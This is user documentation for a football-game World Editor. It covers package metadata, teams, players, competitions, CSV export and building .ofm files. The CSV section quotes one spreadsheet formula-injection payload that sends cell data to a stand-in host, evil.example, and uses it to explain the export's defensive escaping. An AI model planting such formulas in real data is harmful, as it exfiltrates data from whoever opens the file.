# World Editor Guide

The World Editor (formerly the Package Editor) is a built-in, full-page screen for creating and editing `.ofm` packages without writing JSON by hand. It supports all entity types: metadata, confederations, countries, teams, players, youth players, staff, name pools, and competitions.

---

## Opening the Editor

From the main menu, click **World Editor**. You can start from a blank package, open an existing package folder, or open one of the bundled sample packages (see [Sample Packages](#sample-packages)).

---

## Home View

The home view offers:

**New World**
Enter a name and check the suggested ID. You can type your own ID, which also names the project folder. New worlds start with license `CC0-1.0`, minimum game version `0.3.0` and the current calendar year as the base year. You can change these in Metadata.

**Open Package**
Click to open a directory picker. Choose an **existing** package folder (one that already has a `package.json`). The editor loads all entities and validation state.

### Sample Packages

The home view also lists the bundled sample packages. Opening one copies it into an editable working directory so you can explore a complete, valid package as a starting point.

---

## Edit View

The edit view is a three-column, master-detail layout: a **sidebar** of grouped sections on the left, an **entity list** in the middle, and the **edit form** on the right. The sidebar sections are grouped as:

- **Metadata**
- **World** — Confederations, Countries
- **Clubs** — Teams, Players, Youth, Staff, Names
- **Competitions** — Competitions

Each section shows the count of defined entities in its label (e.g. "Teams (4)"). Selecting a section lists its entities in the middle column; selecting a row opens that entity's form on the right without leaving the section.

Changes are written to disk each time you save or edit an entity. Use **Validate** to check everything, and **Build .ofm** when you're ready to distribute.

---

### Metadata Section

Fill in the package's top-level fields:

| Field | Description |
|-------|-------------|
| **Package ID** | Stable slug used as the install key. Use lowercase letters, numbers and hyphens. Example: `bundesliga-2026`. Must be unique across installed packages. |
| **Package Name** | Human-readable display name shown in the world selector. |
| **Description** | Short description shown to players before they start a game. |
| **Version** | Semantic version string. Follow `MAJOR.MINOR.PATCH`. Example: `1.0.0`. |
| **Base Year** | The year the package is about. It does not set the year of a career, which opens in the year the player picks. Example: `2026`. |
| **Author** | Your name or username. |
| **License** | [SPDX license identifier](https://spdx.org/licenses/). Use `CC-BY-4.0` for attribution-required, `CC0-1.0` for public domain, or `All Rights Reserved` for proprietary. |
| **Package Type** | Use `database` for world data, `patch` for updates and `assets` for artwork. See [how packages merge](INSTALLING_PACKAGES.md#multiple-packages-and-merging). |
| **Min Game Version** | Minimum OFM version required to use this package. Use `0.3.0` if unsure. Leave empty for no requirement. |

**Fallback League**

If your package ships teams but no competitions, the engine generates a single-division league containing every team so the world is still playable. This group shapes that league:

| Field | Description |
|-------|-------------|
| **Name** | Display name for the generated league. Leave blank for the localized "Default League". |
| **Legs** | How many times each pair meets — single or double round-robin. Blank uses the engine default (double). |
| **Scope** | Domestic, Regional, Continental, or International. Blank uses the engine default (Domestic). |

Every field is optional, and clearing them all removes the override entirely. A note appears above the fields when the package is actually in this state (teams defined, no competitions). Once you define your own competitions these settings are ignored.

---

### Confederations Section

Confederations define the top-level regional groupings that countries belong to. You only need to add confederations if you are creating fictional groupings not in the built-in catalog.

**Built-in confederation ids:** `europe`, `south-america`, `north-america`, `africa`, `asia`, `oceania`

**Add Confederation** — Opens the confederation form with empty fields.

Each confederation has two fields:
- **Confederation ID** — Stable slug, e.g. `"fictland-union"`. Referenced by countries.
- **Confederation Name** — Display name, e.g. `"Fictland Football Union"`.

---

### Countries Section

Countries define the national identities used in teams and players. Standard football country codes (`ENG`, `ES`, `DE`, `FR`, `IT`, `PT`, `BR`, `AR`, etc.) are built-in and do not need to be defined here.

Add countries when you need fictional countries or country codes not in the built-in catalog.

**Add Country** — Opens the country form.

Each country has three fields:
- **Country ID** — The code used in `team.country` and `player.nationality`. Example: `"NOR"`.
- **Country Name** — Display name. Example: `"Northshire Republic"`.
- **Confederation** — The confederation this country belongs to. Select from confederations defined in the package, or type a built-in id.

---

### Teams Section

The Teams section shows a card list of all clubs in the package. Each card shows the team's primary color swatch, name, and location.

**Add Team** — Opens the team form with empty fields.

**Edit (pencil icon)** — Opens the team form pre-filled with that team's data.

**Delete (trash icon)** — Removes the team immediately from the list.

Each team has the following fields:

| Field | Description |
|-------|-------------|
| **Team ID** | Stable slug used to reference this team in players and competitions. Required. The form suggests one from the name of a new team. Example: `fc-northshire`. |
| **Team Name** | Full display name. Example: `FC Northshire`. |
| **Short Name** | 2–5 character abbreviation for standings tables. Example: `NSH`. |
| **Founded Year** | Optional year the team was founded. If left empty, the engine draws a random year between 1880 and 1959 at world generation. Example: `2005`. |
| **City** | City the team is based in. |
| **Country** | Football country code. Must match a built-in code or a country defined in your package. |
| **Play Style** | Team's tactical tendency. One of: `Balanced`, `Attacking`, `Defensive`, `Possession`, `Counter`, `HighPress`. |
| **Stadium Name** | Optional home stadium name. |
| **Primary Color** | Primary kit color as a hex string. A color swatch updates as you type. |
| **Secondary Color** | Secondary kit color as a hex string. |
| **Reputation Min / Max** | Range (0–1000) from which the engine draws a random reputation at world generation. Higher = more prestigious. |
| **Finance Min / Max** | Budget range in euros drawn randomly at world generation. A club always starts with enough to pay its wages for 16 weeks. |

---

### Players Section

The Players section shows a list of all explicitly authored first-team players. Each entry shows the player's position, name, and club.

Most packages do not need hand-authored players — the engine generates full squads automatically. Use this section when you want specific real-world players (or fictional stars) with precise attributes.

**Add Player** — Opens the player form.

Each player has the following fields:

| Field | Description |
|-------|-------------|
| **Player ID** | Stable slug. Required. The form suggests one from the name of a new player. |
| **First Name / Last Name** | Used for display and name generation. |
| **Club** | Team ID this player starts at. |
| **Nationality** | Country code. Example: `ENG`, `ES`. |
| **Position** | See [Position Values](SCHEMA_REFERENCE.md#position-values) in the Schema Reference. |
| **Preferred Foot** | Right, Left, or Both. Defaults to Right. |
| **Date of Birth** | ISO date `YYYY-MM-DD`. Used to compute age at game start. |
| **Age** | Used when there is no date of birth: the player is this old on the day a career opens, whatever year that is. The form writes both as typed and does not pick between them. |
| **Photo** | Optional player photo asset, bundled into the package. |
| **Overall** | Single ability rating (1–99). The engine generates a realistic attribute spread from this. |
| **Attributes** | Toggle to switch from Overall mode to explicit attribute control. Shows 19 sliders grouped into Physical, Technical, Mental, and Goalkeeper categories. |
| **Potential** | Career ceiling (1–99). Leave it blank and the engine rolls one from the player's ability and age. See [`potential`](SCHEMA_REFERENCE.md#potential--the-career-ceiling) for what it does. |
| **Contract start / end** | Dates `YYYY-MM-DD`. An end is kept exactly as written; a start that is left out is given when a career opens. See [Contracts](SCHEMA_REFERENCE.md#contracts). |
| **Contract length** | Years, as an alternative to an end date (give one or the other, not both). Ends on 30 June of the start year plus the length, or the career opening year plus the length when no start is given. |
| **Wage / Value** | Wage is per week. Left blank, the wage is worked out from the value. |
| **Condition / Morale / Weak foot** | Left blank, the engine decides. The form only keeps each to what it can store; the package check reports a value outside the game's range (for example a weak foot outside 1–5), and explains why. |
| **Alternate positions** | Toggle any specific positions the player can also play. Only for a specific position such as Striker; a general group such as Forward has them worked out from the attributes, and the package check says so. |
| **Career history** | One row per past season: club name, season and appearances, goals and assists. The club is free text, so a club the package does not define can be recorded; the optional *Club in this package* picker links the row to one it does. A new row starts at season 0, which the package check reports until a year is chosen. |

When **Attributes** mode is on, the Overall field is hidden. When **Overall** mode is on, attribute sliders are hidden. The engine uses whichever is set.

**Potential stays visible in both modes.** A ceiling says how far a player can go, which is a separate question from how their current ability was written down.

---

### Youth Section

The Youth section authors academy/youth-squad players. It uses the same form as the Players section, but saved players are flagged `youth: true` and join the club's youth squad rather than its first team. Use it to seed promising academy prospects with specific attributes.

---

### Staff Section

The Staff section authors non-playing staff — assistant managers, coaches, scouts, and physios.

**Add Staff Member** — Opens the staff form.

| Field | Description |
|-------|-------------|
| **Staff ID** | Stable slug. Required. The form suggests one from the name of a new staff member. |
| **First Name / Last Name** | Display name. |
| **Role** | Assistant Manager, Coach, Scout, or Physio. |
| **Specialization** | For coaches: Fitness, Technique, Tactics, Defending, Attacking, Goalkeeping, or Youth. Optional. |
| **Club** | Team ID this staff member belongs to. Leave empty for an unattached / free agent. |
| **Nationality** | Country code. |
| **Date of Birth** | ISO date `YYYY-MM-DD`. |
| **Attributes** | Toggle to set Coaching, Judging Ability, Judging Potential, and Physiotherapy (1–99). |

---

### Names Section

The Names section manages name pools — lists of first and last names per country code used by the engine when generating random players.

Name pools are keyed by country code (e.g. `ENG`, `ES`, `DE`). The engine uses these when generating players for teams of that nationality.

**Add Pool** — Opens the name pool form to create a new country's pool.

**Edit (pencil icon)** — Opens the form for an existing pool.

**Delete (trash icon)** — Removes the pool.

Each name pool form has three fields:
- **Country Code** — The key for this pool. Example: `ENG`. For new pools, this is editable; for existing pools, changing it renames the pool.
- **First Names** — One name per line. Example: `James\nOliver\nHarry`.
- **Last Names** — One name per line. Example: `Smith\nJones\nBrown`.

> **Note:** If no names package is defined, the engine uses its built-in English name pools for all teams.

---

### Competitions Section

The Competitions section lists all competition definitions. Each entry shows the competition's type abbreviation, name, and scope.

**Add Competition** — Opens the competition form.

Each competition form has the following sections:

**Basic Info:**
- **Competition ID** — Stable slug. Example: `eng-premier-league`.
- **Competition Name** — Display name. Example: `Premier League`.
- **Type** — Category: League, Cup, ContinentalClub, InternationalClub, InternationalNation, or FriendlyCup.
- **Scope** — Geographic scope: Domestic, Regional, Continental, or International.
- **Country ID** — Set it for Domestic competitions. A league without one takes no part in the promotion and relegation that Priority sets up.
- **Priority** — Tier rank within a country: **lower is the higher division**. A first division is `0`, a second `1`; gaps are fine. Two tiers of the same pyramid must not share a value, or none of them is promoted or relegated. Tiers filled through `positionRange` berths leave the linear ladder and are exempt. A tier that shares its priority with one of them leaves the ladder too: nothing orders the two, so neither is promoted or relegated except through berths.

**Format:**
- **Format Kind** — `LeagueTable`, `Knockout`, or `GroupAndKnockout`.

**Participants — Explicit Mode:**
Pick clubs from the project. A patch can also reference clubs from its base by
ID in the [competition file](SCHEMA_REFERENCE.md#participants). Check the
combination with `ofm-cli validate my-patch --base my-league`.

**Participants — Selector Mode:**
Choose a selector kind and its parameters:
- `topByReputation` — Top N clubs by reputation in a country; set Country and Count.
- `allInCountry` — All clubs from a country; set Country.
- `allInRegion` — All clubs from a region; set Region.
- `championsOf` — Winners or top finishers of another competition; set Source Competition, and Count to limit how many.

The first three kinds can also leave out the clubs of other competitions: tick them under
**Leave Out Clubs From**. The form shows only what the chosen kind uses. A value the package has
in another field is kept, and a warning says that it changes nothing.

For a complete field reference including berths, season timing, and all selector parameters, see [SCHEMA_REFERENCE.md](SCHEMA_REFERENCE.md).

---

## Exporting to CSV

The Teams and Players sections each have an **Export CSV** button beside their search box. It writes every entity of that type — not just the ones matching the current search — to a `.csv` file you choose.

Use it to edit data in a spreadsheet or compare two versions of a package. Keep the project folder or `.ofm` file to reopen it in the editor. The editor cannot import CSV files.

**Column rules:**

- **The header row is the contract.** There is no version number. Columns are identified by name, so their order does not matter.
- **An empty cell means "omitted", never zero or empty string.** It is how a package says *let the engine decide* — the same meaning a blank field has in the editor's forms.
- **Ranges become two columns.** A team's reputation range exports as `reputationMin` and `reputationMax`, so you can sort and filter on them.
- **The founding year is optional.** The `foundedYear` column holds the year as a number. Treat a blank cell or a missing column as an unknown year. Older exports omitted the column even when the author supplied a year.
- **Players export whichever ability form is set.** A player carries either a single `overall` or an explicit 19-attribute block; a player with only `overall` leaves the attribute columns blank. Where both are present the attribute block is what the engine uses.
- **Youth and first-team players share one file**, told apart by the `youth` column (blank for a first-team player).

Team names, cities, and stadium names are free text, so values containing commas or quotes are quoted properly — a club called `Preston North End, Lancashire` round-trips intact.

**Formula escaping:**

Spreadsheets execute any cell whose text starts with `=`, `+`, `-` or `@`. Because a package's text can come from a package someone else authored, a name like `=HYPERLINK("http://evil.example/?x="&A1,"FC")` would stop being a name and become a live formula as soon as the file was opened. `.ofm` is a data format — installing a package must never run anything — so the export neutralises those cells.

- A **text** cell that would be read as a formula is written with a leading apostrophe, which spreadsheets consume as a "treat this as text" marker. `=1+1` is written as `'=1+1` and displays as `=1+1`.
- **Numeric columns are never escaped.** These include `financeMin`, `financeMax`, `reputationMin`, `reputationMax`, `foundedYear`, `age`, `overall`, `potential` and the 19 player attributes. Both starting budget bounds must be zero or higher. If a draft contains a negative bound, it stays numeric so you can sort the column to find it.
- The escape is **reversible**. It is applied when the cell — ignoring any leading apostrophes — starts with one of the four characters, so a name the author really did write as `'=x` becomes `''=x`. To undo it, drop exactly one leading apostrophe when the remaining text starts with `=`, `+`, `-` or `@`; leave every other cell alone. A name like `'tis` is untouched in both directions.

If you edit the CSV in a spreadsheet and save it back, the apostrophe is usually dropped again on write — that is expected, and a reader must accept both the escaped and unescaped spelling of the same value.

---

## Save, Validate, and Build

These actions appear in the top bar of the edit view.

**Save** (top-right corner)
Writes changed collections and metadata to disk without refreshing the warnings.

**Validate**
Saves the current state first, then runs the same checks as `ofm-cli validate`
on the project folder. The sidebar shows counts and the issues panel lists
errors and warnings. Opening a project also checks for
[unused files under `assets/`](CLI_REFERENCE.md#ofm-cli-validate-path).

If a file holds a play style, kit pattern, preferred foot or package type the game
does not know, a warning lists the accepted values. The form shows the text as it
is written and saving keeps it until you choose another value.

**Build .ofm**
Choose a path outside the project folder. The dialog suggests a filename based on
the package ID. After you choose a path, the editor saves the project and validates it.
If validation fails, it shows the errors and skips the archive.
Cancelling the dialog leaves the project unchanged. Before building, the editor
refreshes the warnings from the saved files. A warning about an unused file,
such as a replaced logo, never blocks the build. The archive still includes
the file. If the editor cannot refresh the warnings, the build still runs
its own validation.

---

## Workflow for a Complete Package

1. Open (or create) your package in the World Editor
2. Fill in Metadata
3. Add Confederations and Countries (if needed for fictional settings)
4. Add Teams
5. Add Players (optional — the engine generates squads automatically)
6. Set up Name Pools (optional — built-in pools are used if absent)
7. Define Competitions
8. Click **Validate** to check everything
9. Click **Build .ofm** when ready to distribute

You can also work alongside the CLI:

```bash
ofm-cli validate /path/to/my-package
```
